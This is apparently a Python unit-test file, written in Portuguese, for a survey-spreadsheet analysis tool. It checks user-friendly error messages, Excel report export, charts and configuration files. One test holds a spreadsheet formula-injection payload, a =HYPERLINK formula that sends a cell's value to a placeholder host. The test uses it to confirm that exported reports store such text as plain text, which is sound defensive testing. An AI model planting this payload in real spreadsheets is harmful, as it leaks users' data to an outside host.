"""Planilhas e configurações com problema geram mensagem clara, nunca erro técnico."""

import tempfile
import unittest
from pathlib import Path

import numpy as np
import openpyxl
import pandas as pd

from apoio import PLANILHA_EXEMPLO, colunas, configuracao_do_notebook

from nucleo.analise import executar
from nucleo.configuracao import (Configuracao, Fator, Grupo, abrir_configuracao, ajustar_a_planilha,
                                 salvar_configuracao)
from nucleo.erros import ErroUsuario
from nucleo.grafico import criar_qupc, salvar_imagem
from nucleo.leitura import abrir_planilha
from nucleo.relatorio import salvar_excel


def _cfg(fatores, **kw):
    return Configuracao(grupos=[Grupo("Todos", None, fatores)], **kw)


class TestConfiguracaoInvalida(unittest.TestCase):

    def setUp(self):
        self.df = abrir_planilha(PLANILHA_EXEMPLO)

    def _erro(self, config):
        with self.assertRaises(ErroUsuario) as ctx:
            executar(self.df, config)
        msg = str(ctx.exception)
        self.assertTrue(msg and msg.endswith("."), msg)
        return msg

    def test_sem_grupos(self):
        self._erro(Configuracao())

    def test_grupo_sem_fator(self):
        self._erro(_cfg([]))

    def test_fator_sem_pergunta(self):
        self.assertIn("não tem nenhuma pergunta", self._erro(_cfg([Fator("F", [])])))

    def test_coluna_inexistente(self):
        self._erro(_cfg([Fator("F", [500])]))

    def test_pergunta_em_dois_fatores(self):
        self._erro(_cfg([Fator("A", [8, 9]), Fator("B", [9, 10])]))

    def test_nomes_repetidos(self):
        self._erro(_cfg([Fator("Gestão", [8]), Fator("gestão", [9])]))

    def test_valor_de_grupo_inexistente(self):
        config = Configuracao(coluna_grupo=5, grupos=[Grupo("X", "Estagiário", [Fator("F", [8])])])
        self.assertIn("Estagiário", self._erro(config))

    def test_mais_de_6_fatores_no_modo_artigo(self):
        self._erro(_cfg([Fator(f"F{i}", [8 + i]) for i in range(7)]))

    def test_rede_avancada_invalida(self):
        config = _cfg([Fator("A", [8]), Fator("B", [9])], modo_rede="avancado")
        config.grupos[0].rede_avancada = "AND(A,"
        self._erro(config)

    def test_coluna_de_texto_como_pergunta(self):
        """Coluna errada (vínculo, texto livre) num fator: vira aviso, não erro técnico."""
        r = executar(self.df, _cfg([Fator("Errado", [5, 8, 9])]))
        self.assertTrue(any("não consegui entender" in a for a in r.avisos))

    def test_coluna_totalmente_vazia(self):
        r = executar(self.df, _cfg([Fator("Vazia", [2, 8, 9])]))  # coluna C está vazia
        self.assertTrue(any("não tem nenhuma resposta" in a for a in r.avisos))

    def test_fator_sem_nenhuma_resposta(self):
        r = executar(self.df, _cfg([Fator("Bom", [8, 9]), Fator("Vazio", [2])]))
        res = r.tabelas["Resultado"].iloc[0]
        self.assertTrue(np.isnan(res["G1n"]))
        self.assertEqual(res["Frase simples (concordância)"],
                         "Não foi possível calcular o resultado deste grupo.")
        criar_qupc(r.resultados_grupos, r.fatores)  # o gráfico também não quebra


class TestPlanilhaBaguncada(unittest.TestCase):

    def test_celulas_vazias_texto_e_fora_da_escala(self):
        df = pd.DataFrame({
            "Grupo": ["A", "A", "A", "B", "B", None],
            "Q1 [x]": ["Concordo totalmente", 4, None, "Talvez", 6, 2],
            "Q2 [y]": [5, " 3 ", 2, 2.5, 1, ""],
            "Q3 [z]": [4, 4, 4, 5, 5, 1],
        })
        config = Configuracao(coluna_grupo=0, grupos=[
            Grupo("A", "A", [Fator("F1", [1, 2]), Fator("F2", [3])]),
            Grupo("B", "B", [Fator("F1", [1, 2]), Fator("F2", [3])]),
        ])
        r = executar(df, config)
        texto = " ".join(r.avisos)
        self.assertIn("não consegui entender", texto)
        self.assertIn("fora da escala", texto)
        self.assertIn("em branco", texto)
        self.assertEqual(len(r.tabelas["Resultado"]), 2)


class TestArquivos(unittest.TestCase):

    def setUp(self):
        self.df = abrir_planilha(PLANILHA_EXEMPLO)
        self.config = configuracao_do_notebook()
        self.tmp = tempfile.TemporaryDirectory()
        self.pasta = Path(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def test_relatorio_excel_tem_todas_as_abas(self):
        r = executar(self.df, self.config)
        caminho = self.pasta / "relatorio.xlsx"
        salvar_excel(caminho, r.tabelas)
        wb = openpyxl.load_workbook(caminho)
        self.assertEqual(wb.sheetnames, ["Resultado", "Fatores", "Itens", "Alfa por fator",
                                         "Alfa por item", "Proposições"])
        self.assertEqual(wb["Itens"].max_row, 64)  # 63 perguntas + cabeçalho

    def test_relatorio_nao_grava_formulas(self):
        """Texto da planilha que começa com "=" (ex.: =HYPERLINK) fica como texto, não fórmula."""
        perigoso = '=HYPERLINK("http://exemplo.invalid/?d="&A2,"clique")'
        tabela = pd.DataFrame({perigoso: [perigoso, "texto normal"], "Valor": [0.5, 0.25]})
        caminho = self.pasta / "relatorio.xlsx"
        salvar_excel(caminho, {"Itens": tabela})
        ws = openpyxl.load_workbook(caminho)["Itens"]
        for celula in (ws["A1"], ws["A2"]):
            self.assertEqual(celula.data_type, "s")
            self.assertEqual(celula.value, perigoso)
        self.assertEqual(ws["B2"].number_format, "0.0000")

    def test_grafico_png(self):
        r = executar(self.df, self.config)
        caminho = self.pasta / "qupc.png"
        salvar_imagem(criar_qupc(r.resultados_grupos, r.fatores), caminho)
        self.assertGreater(caminho.stat().st_size, 10_000)

    def test_configuracao_ida_e_volta(self):
        caminho = self.pasta / "config.json"
        salvar_configuracao(self.config, self.df, caminho)
        config, cab = abrir_configuracao(caminho)
        ajustada, avisos = ajustar_a_planilha(config, cab, self.df)
        self.assertEqual(ajustada, self.config)
        self.assertEqual(avisos, [])

    def test_configuracao_em_planilha_reordenada(self):
        """Nova planilha com colunas em outra ordem e uma pergunta a menos: resultados iguais."""
        caminho = self.pasta / "config.json"
        salvar_configuracao(self.config, self.df, caminho)
        config, cab = abrir_configuracao(caminho)
        nova = self.df.iloc[:, ::-1].drop(columns=self.df.columns[colunas("BS:BS")[0]])
        ajustada, avisos = ajustar_a_planilha(config, cab, nova)
        self.assertEqual(len(avisos), 1)
        self.assertIn("foi retirada do fator 'Habilidades'", avisos[0])
        antes = executar(self.df, self.config).tabelas["Fatores"]
        depois = executar(nova, ajustada).tabelas["Fatores"]
        self.assertAlmostEqual(antes.loc[0, "G1 (certeza)"], depois.loc[0, "G1 (certeza)"])

    def test_configuracao_invalida(self):
        caminho = self.pasta / "outro.json"
        caminho.write_text('{"qualquer": 1}', encoding="utf-8")
        with self.assertRaises(ErroUsuario):
            abrir_configuracao(caminho)
        caminho.write_text("não é json", encoding="utf-8")
        with self.assertRaises(ErroUsuario):
            abrir_configuracao(caminho)


if __name__ == "__main__":
    unittest.main()
